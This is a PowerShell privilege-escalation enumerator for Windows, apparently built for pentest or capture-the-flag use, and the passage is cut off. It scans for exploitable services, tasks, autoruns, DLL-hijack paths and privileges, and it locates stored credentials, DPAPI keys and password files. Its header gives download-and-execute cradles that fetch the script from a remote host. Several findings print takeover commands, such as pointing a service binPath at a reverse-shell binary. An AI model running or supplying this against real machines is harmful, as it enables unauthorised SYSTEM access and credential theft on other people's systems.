<#
  cheat-enum.ps1  —  focused Windows privesc enumerator
  Only checks the vectors in the PrivEsc [NEW] cheatsheet. Every hit is tagged
  with its card letter (A-T) so you jump straight to the card. No rabbit holes.

  Fast pass (default):
    iwr http://<IP>/cheat-enum.ps1 -OutFile C:\Windows\Temp\ce.ps1; . C:\Windows\Temp\ce.ps1
    IEX(New-Object Net.WebClient).DownloadString('http://<IP>/cheat-enum.ps1')
  Add the full credential/secret crawl (card Q) - set $Deep first:
    $Deep=$true; . C:\Windows\Temp\ce.ps1
    $Deep=$true; IEX(New-Object Net.WebClient).DownloadString('http://<IP>/cheat-enum.ps1')
  Services: any run-as account; filtered to binaries outside C:\Windows to kill the noise.
#>

if(-not (Test-Path variable:Deep)){ $Deep = $false }
$ErrorActionPreference = 'SilentlyContinue'
$hits = New-Object System.Collections.Generic.List[string]
function Sec($t){ Write-Host "`n`n==== $t ====`n" -ForegroundColor Cyan }
function Hit($card,$msg){ Write-Host "  [$card] $msg" -ForegroundColor Green; $hits.Add($card) }
function Note($msg){ Write-Host "  $msg" -ForegroundColor DarkGray }
function Gap(){ Write-Host "" }   # blank line to separate blocks within a section

# --- current user's SID set (user + every group token: Users, Everyone, Authenticated, Interactive...) ---
$id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
$mySids = @($id.User.Value) + @($id.Groups | ForEach-Object { $_.Value })
$meShort = ($id.Name -split '\\')[-1]   # bare username, used by the tasks + ports sections

# --- writable test for a file/folder, against MY token. Mask = write/dangerous bits ONLY
#     (no composite Modify/FullControl - those bundle read bits and would false-positive) ---
$fsMask = ([System.Security.AccessControl.FileSystemRights]'WriteData,AppendData,Write,WriteAttributes,WriteExtendedAttributes,Delete,ChangePermissions,TakeOwnership').value__
function Test-FSWritable($p){
  if(-not $p){ return $false }
  try{ $acl = Get-Acl -LiteralPath $p -ErrorAction Stop }
  catch{
    # Get-Acl failed -> fall back to icacls. Anchor the identity to "<name>:(" so it matches a real ACE,
    # not the literal \Users etc. inside the path, and require a write perm on the same line.
    $names = @('Everyone','BUILTIN\Users','Authenticated Users',$id.Name)
    $wre = '\((?:[^)]*,)?(F|M|W|WD|AD|WDAC|WO)(?:,[^)]*)?\)'
    foreach($line in (icacls $p 2>$null)){
      if($line -notmatch $wre){ continue }
      foreach($n in $names){ if($n -and $line -match ('(?:^|\s)' + [regex]::Escape($n) + ':')){ return $true } }
    }
    return $false
  }
  foreach($ace in $acl.Access){
    if($ace.AccessControlType -ne 'Allow'){ continue }
    try{ $sid = $ace.IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value }catch{ continue }
    if(($mySids -contains $sid) -and ($ace.FileSystemRights.value__ -band $fsMask)){ return $true }
  }
  return $false
}
$rkMask = ([System.Security.AccessControl.RegistryRights]'SetValue,CreateSubKey,Delete,ChangePermissions,TakeOwnership').value__
function Test-RegWritable($p){
  try{ $acl = Get-Acl -LiteralPath $p -ErrorAction Stop }catch{ return $false }
  foreach($ace in $acl.Access){
    if($ace.AccessControlType -ne 'Allow'){ continue }
    try{ $sid = $ace.IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value }catch{ continue }
    if(($mySids -contains $sid) -and ($ace.RegistryRights.value__ -band $rkMask)){ return $true }
  }
  return $false
}
# pull the clean binary path out of a service PathName (handles quotes + spaces + args; .exe and .sys drivers)
function Get-BinPath($pn){
  if(-not $pn){ return $null }
  $pn = $pn.Trim()
  if($pn.StartsWith('"')){ return ($pn.Substring(1) -split '"')[0] }
  $m = [regex]::Match($pn,'^(.*?\.(?:exe|sys|com|scr))\b',[System.Text.RegularExpressions.RegexOptions]::IgnoreCase)
  if($m.Success){ return $m.Groups[1].Value }
  return ($pn -split ' ')[0]
}
# pull candidate file paths out of an argument string (scripts passed to powershell/cmd/wscript)
function Get-ArgPaths($a){
  if(-not $a){ return @() }
  $out = @()
  foreach($m in [regex]::Matches($a,'"([a-zA-Z]:\\[^"]+)"')){ $out += $m.Groups[1].Value }
  foreach($m in [regex]::Matches($a,'(?i)([a-zA-Z]:\\[^":]*?\.(?:ps1|bat|cmd|vbs|js|exe|dll|py|jar))(?=\s|$|")')){ $out += $m.Groups[1].Value }
  return ($out | Select-Object -Unique)
}

# --- Phantom-DLL detection for card N (no Procmon). PE import parser + DLL search-order simulator
#     adapted from FunwayHQ/Find-HijackDLL (MIT). Finds DLLs a binary imports that resolve NOWHERE
#     in the search path = you can plant them (phantom hijack). ---
$dllIgnore = @('kernel32.dll','ntdll.dll','user32.dll','gdi32.dll','advapi32.dll','shell32.dll','ole32.dll',
  'oleaut32.dll','msvcrt.dll','ucrtbase.dll','combase.dll','rpcrt4.dll','sechost.dll','bcrypt.dll','kernelbase.dll',
  'msvcp_win.dll','win32u.dll','mscoree.dll','gdiplus.dll','comctl32.dll','comdlg32.dll','ws2_32.dll','shlwapi.dll',
  'setupapi.dll','crypt32.dll','gdi32full.dll','imm32.dll')
function Test-IgnoreDll($n){ $l=$n.ToLower(); if($dllIgnore -contains $l){ return $true }; foreach($p in 'api-ms-','ext-ms-','ieshims'){ if($l.StartsWith($p)){ return $true } }; return $false }
function Get-PEImports($FilePath){
  if(-not (Test-Path $FilePath)){ return @() }
  $stream=$null; $r=$null
  try{
    $stream=[IO.File]::OpenRead($FilePath); $r=New-Object IO.BinaryReader($stream)
    if($r.ReadUInt16() -ne 0x5A4D){ return @() }
    $stream.Position=0x3C; $pe=$r.ReadUInt32(); $stream.Position=$pe
    if($r.ReadUInt32() -ne 0x00004550){ return @() }
    $null=$r.ReadUInt16(); $nSec=$r.ReadUInt16(); $stream.Position+=12; $optSz=$r.ReadUInt16(); $null=$r.ReadUInt16()
    $optStart=$stream.Position; $magic=$r.ReadUInt16()
    if($magic -eq 0x10B){ $stream.Position=$optStart+104 } elseif($magic -eq 0x20B){ $stream.Position=$optStart+120 } else { return @() }
    $impRVA=$r.ReadUInt32(); $null=$r.ReadUInt32()
    if($impRVA -eq 0){ return @() }
    $stream.Position=$optStart+$optSz; $sec=@()
    for($i=0;$i -lt $nSec;$i++){ $null=$r.ReadBytes(8); $vs=$r.ReadUInt32(); $va=$r.ReadUInt32(); $null=$r.ReadUInt32(); $rp=$r.ReadUInt32(); $stream.Position+=16; $sec+=[PSCustomObject]@{VA=$va;VS=$vs;RP=$rp} }
    function RVA2Off($rva){ foreach($s in $sec){ if($rva -ge $s.VA -and $rva -lt ($s.VA+$s.VS)){ return $rva-$s.VA+$s.RP } }; return $null }
    $io=RVA2Off $impRVA; if($null -eq $io){ return @() }
    $dlls=@(); $stream.Position=$io
    while($true){
      $null=$r.ReadUInt32(); $null=$r.ReadUInt32(); $null=$r.ReadUInt32(); $nameRVA=$r.ReadUInt32(); $null=$r.ReadUInt32()
      if($nameRVA -eq 0){ break }
      $no=RVA2Off $nameRVA; if($null -eq $no){ continue }
      $save=$stream.Position; $stream.Position=$no; $nb=@()
      while($true){ $b=$r.ReadByte(); if($b -eq 0){ break }; $nb+=$b; if($nb.Count -gt 260){ break } }
      $stream.Position=$save
      $nm=[Text.Encoding]::ASCII.GetString($nb); if($nm){ $dlls+=$nm.ToLower() }
    }
    return ($dlls | Sort-Object -Unique)
  }catch{ return @() }
  finally{ if($r){ $r.Close() }; if($stream){ $stream.Close() } }
}
# search-order inputs read ONCE at startup (Resolve-DLLPath uses these for every import, no per-call registry hits)
$knownDlls = @()
try{ $kd=Get-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Session Manager\KnownDLLs' -ErrorAction SilentlyContinue
     $knownDlls = @($kd.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object { "$($_.Value)".ToLower() }) }catch{}
$safeDllSearch = $true
try{ $rv=Get-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Session Manager' -Name SafeDllSearchMode -ErrorAction SilentlyContinue; if($rv -and $rv.SafeDllSearchMode -eq 0){ $safeDllSearch=$false } }catch{}
$pathDirs = @(($env:PATH -split ';') | Where-Object { $_ } | ForEach-Object { $_.Trim() })
function Resolve-DLLPath($DLLName,$ApplicationDir){
  if($knownDlls -contains $DLLName.ToLower()){ return "$env:SystemRoot\System32\$DLLName" }
  $paths=@($ApplicationDir); if(-not $safeDllSearch){ $paths+=(Get-Location).Path }
  $paths+="$env:SystemRoot\System32","$env:SystemRoot\System","$env:SystemRoot"; if($safeDllSearch){ $paths+=(Get-Location).Path }
  $paths+=$pathDirs
  foreach($d in $paths){ if($d -and (Test-Path (Join-Path $d $DLLName))){ return (Join-Path $d $DLLName) } }
  return $null
}
function Get-MissingImports($Exe){
  if(-not $Exe -or -not (Test-Path $Exe)){ return @() }
  $ad=Split-Path $Exe -Parent; $out=@()
  foreach($d in (Get-PEImports $Exe)){ if(Test-IgnoreDll $d){ continue }; if($null -eq (Resolve-DLLPath $d $ad)){ $out+=$d } }
  return ($out | Select-Object -Unique)
}

Write-Host @'
          _____________
         |   isuk4     |
         |_____________|
                |
         .------'------.
        /   (o)   (o)   \
       |       <>        |
        \    cheat-enum  /
         '-------------'
         /  \       /  \
        |__|         |__|
        capybara privesc
'@ -ForegroundColor Yellow
Write-Host "whoami: $($id.Name)   (Deep=$Deep)" -ForegroundColor Yellow
# Elevation guard: if run elevated, the token can write everywhere -> writable checks are meaningless for privesc
$elevated = ([Security.Principal.WindowsPrincipal]$id).IsInRole([Security.Principal.WindowsBuiltinRole]::Administrator)
if($elevated){
  Write-Host "[!] RUNNING ELEVATED (high integrity). Writable file/folder/service/task hits below reflect your ADMIN token" -ForegroundColor Red
  Write-Host "[!] and will flag nearly everything in Program Files - these are NOT low-priv wins. Re-run as the" -ForegroundColor Red
  Write-Host "[!] UNPRIVILEGED user you are escalating from for meaningful results." -ForegroundColor Red
}
Write-Host "KEY: green [X] = exploitable finding, go work Card X  |  grey = context/info, not a finding" -ForegroundColor DarkGray

# ================= LOGGED-ON USERS (query user) =================
Sec "Logged-on users (query user / qwinsta)"
$qu = quser 2>$null; if(-not $qu){ $qu = qwinsta 2>$null }
if($qu){
  $qu | ForEach-Object { Note ($_.TrimEnd()) }
  if($qu | Select-Object -Skip 1 | Where-Object { $_ -notmatch '^>' -and $_ -match 'Active' }){
    Note 'Another active session present -> token theft (F/C) or creds to reuse (A); logon-triggered cards (M) will fire'
  }
} else { Note 'quser/qwinsta unavailable (restricted shell) - try: Get-CimInstance Win32_LoggedOnUser' }

# ================= TOKEN PRIVILEGES  (C,E,F,G,P) =================
Sec "Privileges (Disabled still counts)"
$priv = (whoami /priv) -join "`n"
$privMap = [ordered]@{
  'SeImpersonatePrivilege'        = @('C','impersonate SYSTEM token (Potato)')
  'SeAssignPrimaryTokenPrivilege' = @('C','assign primary token (Potato)')
  'SeBackupPrivilege'             = @('E','read any file / dump hives')
  'SeRestorePrivilege'            = @('E','write any file (pairs w/ SeBackup)')
  'SeDebugPrivilege'              = @('F','dump LSASS / steal SYSTEM token')
  'SeTakeOwnershipPrivilege'      = @('G','own + re-ACL any file')
  'SeLoadDriverPrivilege'         = @('P','load Capcom.sys -> kernel')
}
foreach($k in $privMap.Keys){ if($priv -match $k){ Hit $privMap[$k][0] "$k  ->  $($privMap[$k][1])" } }

# ================= GROUPS  (E,H,O,Q) =================
Sec "Interesting groups"
$grp = (whoami /groups) -join "`n"
$grpMap = [ordered]@{
  'S-1-5-32-551' = @('E','Backup Operators -> read hives')
  'S-1-5-32-549' = @('H','Server Operators -> edit a service')
  'S-1-5-32-573' = @('Q','Event Log Readers -> read Security log for creds')
  'DnsAdmins'    = @('O','DnsAdmins -> serverlevelplugindll')
}
foreach($k in $grpMap.Keys){ if($grp -match [regex]::Escape($k)){ Hit $grpMap[$k][0] $grpMap[$k][1] } }
if($grp -match 'S-1-5-32-544'){ Note 'You are in Administrators (maybe UAC-filtered -> RunasCs --bypass-uac / RDP)' }

# ================= SAVED CREDS  (B) =================
Sec "Saved credentials (cmdkey)"
$ck = cmdkey /list 2>$null
if($ck -match 'Target:'){ $ck | Where-Object {$_ -match 'Target:|User:'} | ForEach-Object { Hit 'B' ($_.Trim()) } }
else{ Note 'none' }

# ================= AlwaysInstallElevated  (D) =================
Sec "AlwaysInstallElevated (both must be 0x1)"
$hklmAIE = (reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>$null) -match '0x1'
$hkcuAIE = (reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>$null) -match '0x1'
if($hklmAIE -and $hkcuAIE){ Hit 'D' 'both keys = 0x1  ->  msiexec /i rshell.msi' } else { Note "HKLM=$([bool]$hklmAIE) HKCU=$([bool]$hkcuAIE) (need both)" }

# ================= SERVICES  (H,I,J,K,N) =================
# Any run-as account is reported (binaries outside C:\Windows only, to cut noise). LocalService/
# NetworkService services are kept and labelled too, because a shell as them still has SeImpersonate
# -> card C. The run-as account + payoff are shown so you know exactly what each service gives you.
Sec "Services  (outside C:\Windows; run-as account shown)"
$svcs = Get-CimInstance Win32_Service | Where-Object { $_.PathName -and (Get-BinPath $_.PathName) -notmatch '(?i)^C:\\Windows' }
$wk = @{ WD='S-1-1-0'; AU='S-1-5-11'; BU='S-1-5-32-545'; IU='S-1-5-4'; SU='S-1-5-6'; AN='S-1-5-7'; BA='S-1-5-32-544'; SY='S-1-5-18' }
foreach($s in $svcs){
  $bin = Get-BinPath $s.PathName
  $dir = try{ Split-Path $bin -Parent }catch{ $null }
  $acct = $s.StartName
  $payoff = if($acct -match 'LocalSystem'){ 'SYSTEM' }
            elseif($acct -match 'LocalService|NetworkService'){ "$acct (has SeImpersonate -> card C)" }
            else { "$acct (named account)" }
  # --- parse the service DACL ONCE: every right granted to MY token (drives the restart tag AND card H) ---
  $sddl = (& sc.exe sdshow $s.Name 2>$null) -join ''
  $myRights = @(); $denied = @()
  if($sddl -match 'D:'){
    foreach($m in [regex]::Matches($sddl,'\(([AD]);[^;]*;([^;]*);[^;]*;[^;]*;([^\)]+)\)')){
      $asid = $m.Groups[3].Value; if($wk.ContainsKey($asid)){ $asid = $wk[$asid] }
      if($mySids -contains $asid){
        $toks = [regex]::Matches($m.Groups[2].Value,'..') | ForEach-Object { $_.Value }
        if($m.Groups[1].Value -eq 'A'){ $myRights += $toks } else { $denied += $toks }
      }
    }
  }
  # a deny ACE revokes a right regardless of any allow -> subtract denied rights
  $myRights = @($myRights | Select-Object -Unique | Where-Object { $_ -notin $denied })
  $all      = @($myRights | Where-Object { $_ -in 'GA','WD','WO' }).Count -gt 0
  $canCfg   = $all -or (@($myRights | Where-Object { $_ -in 'DC','GW' }).Count -gt 0)
  $canStart = $all -or (@($myRights | Where-Object { $_ -in 'RP','GX' }).Count -gt 0)
  $canStop  = $all -or (@($myRights | Where-Object { $_ -in 'WP','GX' }).Count -gt 0)
  $canRestart = $canStart -and $canStop
  # fires: = WHEN your planted binary/DLL actually runs. Only an AUTO service comes back on a reboot;
  #         a Manual one runs only when invoked on-demand; a Disabled one never runs without change-config.
  $fires = if($canRestart){ 'fires:NOW (you can sc stop/start it)' }
           elseif($s.StartMode -match 'Auto'){ if($priv -match 'SeShutdownPrivilege'){ 'fires:ON REBOOT (force it: shutdown /r)' } else { 'fires:ON REBOOT (AUTO - wait for one)' } }
           elseif($s.StartMode -match 'Manual'){ 'fires:ON-DEMAND ONLY (Manual - you cannot trigger it yourself)' }
           else { "fires:NEVER ($($s.StartMode) - needs change-config to enable first)" }
  Note "$($s.Name)  as[$acct]  [$($s.State)/$($s.StartMode)]  $fires  $bin"

  # I - writable file referenced ANYWHERE in the service command line (PowerUp Get-ModifiableServiceFile:
  #     the binary AND any helper exe/dll/script passed in its arguments, not just the main binary)
  $svcFiles = @(); if($bin){ $svcFiles += $bin }; $svcFiles += (Get-ArgPaths $s.PathName)
  foreach($sf in ($svcFiles | Select-Object -Unique)){
    if((Test-Path $sf) -and (Test-FSWritable $sf)){
      if($sf -ieq $bin){ Hit 'I' "service EXE writable: $sf  (svc $($s.Name), gives $payoff; $fires)" }
      else{ Hit 'I' "writable file in service args: $sf  (svc $($s.Name), gives $payoff; $fires)" }
    }
  }
  # N - plant a DLL in the service folder (and name the exact phantom DLL to drop)
  if($dir -and (Test-FSWritable $dir)){
    Hit 'N' "service FOLDER writable: $dir  (svc $($s.Name), gives $payoff; $fires)"
    foreach($d in (Get-MissingImports $bin)){ Hit 'N' "   ^ phantom DLL to plant: $d  ->  $dir\$d" }
  }
  # J - unquoted path with a space: exploitable ONLY if an intermediate dir is writable (Windows tries
  #     C:\Program.exe, C:\Program Files\Vuln.exe, ... -> plant the .exe in whichever dir you can write)
  if($s.PathName.Trim() -notmatch '^"' -and $bin -match ' '){
    $jhit=$false; $prefix=''; $words = $bin -split ' '
    for($i=0; $i -lt $words.Count-1; $i++){
      $prefix = if($prefix){ "$prefix $($words[$i])" } else { $words[$i] }
      $cand = "$prefix.exe"; $cdir = Split-Path $cand -Parent
      if($cdir -and (Test-Path $cdir) -and (Test-FSWritable $cdir)){
        Hit 'J' "unquoted path EXPLOITABLE: plant $cand (writable $cdir) for $($s.PathName)  (svc $($s.Name), gives $payoff; $fires)"; $jhit=$true; break
      }
    }
    if(-not $jhit -and $acct -notmatch 'LocalService|NetworkService'){ Note "unquoted path candidate (no writable intermediate dir found): $($s.PathName)  (svc $($s.Name))" }
  }
  # K - writable service registry key
  if(Test-RegWritable "HKLM:\SYSTEM\CurrentControlSet\Services\$($s.Name)"){ Hit 'K' "service reg key writable: $($s.Name)  ->  set ImagePath (gives $payoff; $fires)" }
  # H - change-config + start + stop = full takeover NOW; change-config only = set binPath then wait for reboot
  if($canCfg -and $canStart -and $canStop){
    Hit 'H' "FULL service takeover: $($s.Name)  (change-config + start + stop; rights $($myRights -join ',')) -> sc.exe config `"$($s.Name)`" binPath= C:\Windows\Temp\rshell.exe ; sc.exe stop `"$($s.Name)`" ; sc.exe start `"$($s.Name)`"  (=SYSTEM, no reboot)"
  }
  elseif($canCfg){
    Hit 'H' "change-config only on $($s.Name)  (rights $($myRights -join ','); can't start/stop yourself) -> set binPath + obj= LocalSystem, then WAIT FOR REBOOT"
  }
  Gap
}

# ================= SCHEDULED TASKS  (L) =================
# Checks BOTH the Execute binary AND any script path inside Arguments
# (e.g. powershell.exe -File C:\scripts\job.ps1  ->  the writable thing is job.ps1, not powershell.exe)
Sec "Scheduled tasks (non-Microsoft) running a file/script you can write"
try{
  Get-ScheduledTask | Where-Object {
    $_.TaskPath -notlike '\Microsoft*' -and $_.Principal.UserId -and
    $_.Principal.UserId -notmatch 'LocalService|NetworkService|^(Users|Authenticated Users|INTERACTIVE|Everyone)$' -and
    ($_.Principal.UserId -split '\\')[-1] -ne $meShort
  } | ForEach-Object {
    $tn=$_.TaskName; $pu=$_.Principal.UserId
    foreach($act in @($_.Actions)){
      Note "$tn  [$pu]  $($act.Execute) $($act.Arguments)"
      $cands = @(); $e = Get-BinPath $act.Execute; if($e){ $cands += $e }
      $cands += (Get-ArgPaths $act.Arguments)
      foreach($c in ($cands | Select-Object -Unique)){
        if((Test-Path $c) -and (Test-FSWritable $c)){ Hit 'L' "task '$tn' [$pu] -> writable file: $c" }
        else{ $pd = Split-Path $c -Parent; if($pd -and (Test-Path $pd) -and (Test-FSWritable $pd)){ Hit 'L' "task '$tn' [$pu] -> writable folder for: $c" } }
      }
    }
    Gap
  }
}catch{ Note 'Get-ScheduledTask unavailable (old box) - use schtasks /query /fo LIST /v' }

# ================= AUTORUNS  (M) =================
# Three routes, all fire as whoever logs on next (admin logon = admin shell):
#  1 overwrite the binary an autorun points at   2 drop into a writable Startup folder   3 repoint a writable Run-key value
Sec "Autorun: writable binary / Startup folder / Run-key value"
# route 1 - autorun entry points at a binary you can overwrite
Get-CimInstance Win32_StartupCommand | ForEach-Object {
  $exe = Get-BinPath $_.Command
  if($exe -and (Test-Path $exe) -and (Test-FSWritable $exe)){ Hit 'M' "autorun binary writable: $exe  [$($_.Location)] -> runs at next logon" }
}
# route 2 - a Startup folder you can write into (drop your own exe/.lnk, no existing file needed)
$startups = @("$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp")
$startups += (Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup' -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object { $_.FullName })
foreach($sf in ($startups | Select-Object -Unique)){
  if((Test-Path $sf) -and (Test-FSWritable $sf)){
    $who = if($sf -match 'ProgramData'){ 'ANY user (admin logon = admin shell)' } else { "user $(($sf -split '\\')[2])" }
    Hit 'M' "Startup FOLDER writable: $sf  -> fires at $who logon"
  }
}
# route 3 - a Run/RunOnce registry VALUE you can write (repoint it at your payload; HKLM fires for any logon)
'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run',
'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce',
'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run',
'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\RunOnce' | ForEach-Object {
  if((Test-Path $_) -and (Test-RegWritable $_)){ Hit 'M' "Run key value writable: $_  -> reg add payload, fires at next logon" }
}

# ================= WRITABLE %PATH% DIRS  (N) =================
Sec "Writable %PATH% directories (DLL hijack surface)"
# dedupe PATH (machine+user overlap); tag profile-local dirs (expected, low value) vs system-wide (the real ones)
($env:PATH -split ';') | Where-Object { $_ } | ForEach-Object { $_.Trim().TrimEnd('\') } | Select-Object -Unique | ForEach-Object {
  $d = $_
  if((Test-Path $d) -and (Test-FSWritable $d)){
    # match the ACE identity (BUILTIN\Users etc.), not the literal \Users in the path
    $g = icacls $d 2>$null | Select-String 'Everyone|BUILTIN\\Users|Authenticated Users' | Select-String '\((?:[^)]*,)?(F|M|W|WD|AD|WDAC|WO)(?:,[^)]*)?\)' | Select-Object -First 1
    $tag = if($d -like "$env:SystemDrive\Users\*"){ ' [your profile - low value unless a privileged proc searches it]' } else { ' [SYSTEM-WIDE - real if a SYSTEM/admin proc loads from PATH]' }
    Hit 'N' ("writable PATH dir: $d$tag" + $(if($g){ "  |  " + $g.ToString().Trim() } else { "" }))
  }
}

# DEEP: phantom/missing DLLs across all non-Windows service + process binaries (card N, PE import scan)
if($Deep){
  Sec "DEEP: phantom/missing DLLs (PE import analysis, no Procmon)"
  $seenDll = @{}
  foreach($s in $svcs){
    $b = Get-BinPath $s.PathName; if(-not $b -or -not (Test-Path $b)){ continue }
    $bd = Split-Path $b -Parent
    foreach($d in (Get-MissingImports $b)){
      $k = "$($d.ToLower())|$($bd.ToLower())"; if($seenDll[$k]){ continue }; $seenDll[$k]=$true
      $w = Test-FSWritable $bd
      Hit 'N' ("missing DLL '$d' for svc $($s.Name) in $bd" + $(if($w){' [FOLDER WRITABLE -> plant now]'}else{' [folder not writable; plant via a writable PATH dir]'}))
    }
  }
  Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Path -and $_.Path -notmatch '(?i)\\Windows\\' } | Sort-Object Path -Unique | ForEach-Object {
    $pp=$_.Path; $pd=Split-Path $pp -Parent; $pn=$_.ProcessName
    foreach($d in (Get-MissingImports $pp)){
      $k = "$($d.ToLower())|$($pd.ToLower())"; if($seenDll[$k]){ continue }; $seenDll[$k]=$true
      if(Test-FSWritable $pd){ Hit 'N' "missing DLL '$d' for proc $pn in $pd [FOLDER WRITABLE -> plant now]" }
    }
  }
}

# ================= DPAPI BLOBS  (R) =================
Sec "DPAPI blobs + master keys + vault (card R)"
# credential BLOBS (encrypted secrets) - files only, not the container directory
$credDirs = @("$env:LOCALAPPDATA\Microsoft\Credentials","$env:APPDATA\Microsoft\Credentials") +
            @(Get-ChildItem 'C:\Users\*\AppData\*\Microsoft\Credentials' -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object { $_.FullName })
$credDirs | Select-Object -Unique | ForEach-Object {
  Get-ChildItem $_ -File -Force -ErrorAction SilentlyContinue | ForEach-Object { Hit 'R' "blob: $($_.FullName)" }
}
# MASTER KEYS - descend into Protect\<SID>\ and list the GUID key files (+ Preferred pointer + CREDHIST)
$protDirs = @("$env:APPDATA\Microsoft\Protect") +
            @(Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Protect' -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object { $_.FullName })
$protDirs | Select-Object -Unique | ForEach-Object {
  if(Test-Path (Join-Path $_ 'CREDHIST')){ Note "  CREDHIST (password history): $(Join-Path $_ 'CREDHIST')" }
  Get-ChildItem $_ -Directory -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^S-1-5-' } | ForEach-Object {
    if(Test-Path (Join-Path $_.FullName 'Preferred')){ Note "  Preferred masterkey pointer in $($_.Name)" }
    Get-ChildItem $_.FullName -File -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^[0-9a-fA-F]{8}-' } | ForEach-Object { Hit 'R' "masterkey: $($_.FullName)" }
  }
}
# VAULT (separate credential store - RDP / scheduled-task / IE creds)
@("$env:LOCALAPPDATA\Microsoft\Vault","$env:APPDATA\Microsoft\Vault") | ForEach-Object {
  Get-ChildItem $_ -Recurse -File -Force -ErrorAction SilentlyContinue | ForEach-Object { Hit 'R' "vault: $($_.FullName)" }
}

# ================= LOCAL-ONLY SERVICES  (S) =================
# A loopback listener only matters if it runs as SOMEONE ELSE (SYSTEM/other user) - then you talk to it
# locally and inherit its privileges. Listeners running as YOU are not targets. So resolve the owner.
Sec "Ports on 127.0.0.1 only  (targets = not running as you)"
$listen = netstat -ano | Select-String 'LISTENING' | Select-String '127\.0\.0\.1|\[::1\]'
if($listen){
  # resolve owners ONLY for the listening PIDs (one WMI filter + a few GetOwner calls, not one per process)
  $lpids = @($listen | ForEach-Object { (($_ -replace '\s+',' ').Trim() -split ' ')[-1] } | Select-Object -Unique | Where-Object { $_ -match '^\d+$' })
  $owners = @{}
  if($lpids){
    $filter = ($lpids | ForEach-Object { "ProcessId=$_" }) -join ' OR '
    Get-CimInstance Win32_Process -Filter $filter -ErrorAction SilentlyContinue | ForEach-Object {
      try{ $o = Invoke-CimMethod -InputObject $_ -MethodName GetOwner -ErrorAction SilentlyContinue
           if($o.ReturnValue -eq 0 -and $o.User){ $owners[[int]$_.ProcessId] = "$($o.Domain)\$($o.User)" } }catch{}
    }
  }
  $listen | ForEach-Object {
    $c = ($_ -replace '\s+',' ').Trim() -split ' '
    if($c[-1] -notmatch '^\d+$'){ return }   # skip any line whose last field isn't a PID (guards the [int] cast)
    $procPid=[int]$c[-1]; $local=$c[1]; $pname=(Get-Process -Id $procPid -ErrorAction SilentlyContinue).ProcessName
    $own = $owners[$procPid]; if(-not $own){ $own = 'SYSTEM/service (owner not readable = not yours)' }
    if($own -match "\\$([regex]::Escape($meShort))$"){ Note "$local  $pname (pid $procPid) as $own  -> runs as YOU, not a target" }
    else{ Hit 'S' "$local  $pname (pid $procPid)  as $own  <- OTHER account: searchsploit '$pname', try talking to it locally" }
  }
} else { Note 'none' }

# installed software + versions (the "odd software" half of card S) - cross-ref the non-Microsoft ones with searchsploit
Sec "Installed software (versions -> searchsploit the odd/third-party ones)"
'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*',
'HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*',
'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*' |
  ForEach-Object { Get-ItemProperty $_ -ErrorAction SilentlyContinue } |
  Where-Object { $_.DisplayName } |
  Select-Object DisplayName,DisplayVersion,Publisher -Unique |
  Sort-Object DisplayName |
  ForEach-Object { Note ("{0,-55} {1,-18} {2}" -f $_.DisplayName, $_.DisplayVersion, $_.Publisher) }

# ================= FAST CRED SPOTS  (Q/A) =================
Sec "Quick password spots (fast; use `$Deep for full crawl)"
Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt' -Force -ErrorAction SilentlyContinue | ForEach-Object { Hit 'Q' "PS history: $($_.FullName)" }
# PowerShell transcripts: read the configured output dir from policy, then sweep it + the defaults
$tsGlobs = @('C:\Users\*\Documents\PowerShell_transcript*.txt','C:\Transcripts\*','C:\ProgramData\*ranscript*\*')
foreach($rk in 'HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription','HKLM\SOFTWARE\Wow6432Node\Policies\Microsoft\Windows\PowerShell\Transcription'){
  $od = reg query $rk /v OutputDirectory 2>$null | Select-String 'OutputDirectory'
  if($od){ $dir = (($od.ToString() -split 'REG_SZ')[-1]).Trim(); if($dir){ Hit 'Q' "transcription ENABLED -> $dir"; $tsGlobs += (Join-Path $dir 'PowerShell_transcript*.txt') } }
  elseif(reg query $rk /v EnableTranscripting 2>$null | Select-String '0x1'){ Note 'transcription enabled, default dir (user Documents)' }
}
$tsGlobs | ForEach-Object { Get-ChildItem $_ -Force -ErrorAction SilentlyContinue } | ForEach-Object { Hit 'Q' "transcript: $($_.FullName)" }
'C:\unattend.xml','C:\Windows\Panther\Unattend.xml','C:\Windows\Panther\Autounattend.xml','C:\Windows\system32\sysprep\sysprep.xml','C:\Windows\system32\sysprep\sysprep.inf' | ForEach-Object {
  if(Test-Path $_){ Hit 'Q' "answer file: $_" }
}
if(Test-Path 'HKCU:\Software\SimonTatham\PuTTY\Sessions'){ Hit 'Q' 'PuTTY sessions in registry (reg query .../Sessions /s)' }
if((reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>$null | Select-String 'DefaultPassword')){ Hit 'A' 'Autologon DefaultPassword set in Winlogon' }

# ================= DEEP CRED / SECRET HUNT  (Q/R/A) =================
if($Deep){
  Sec "DEEP: credential & secret hunt"

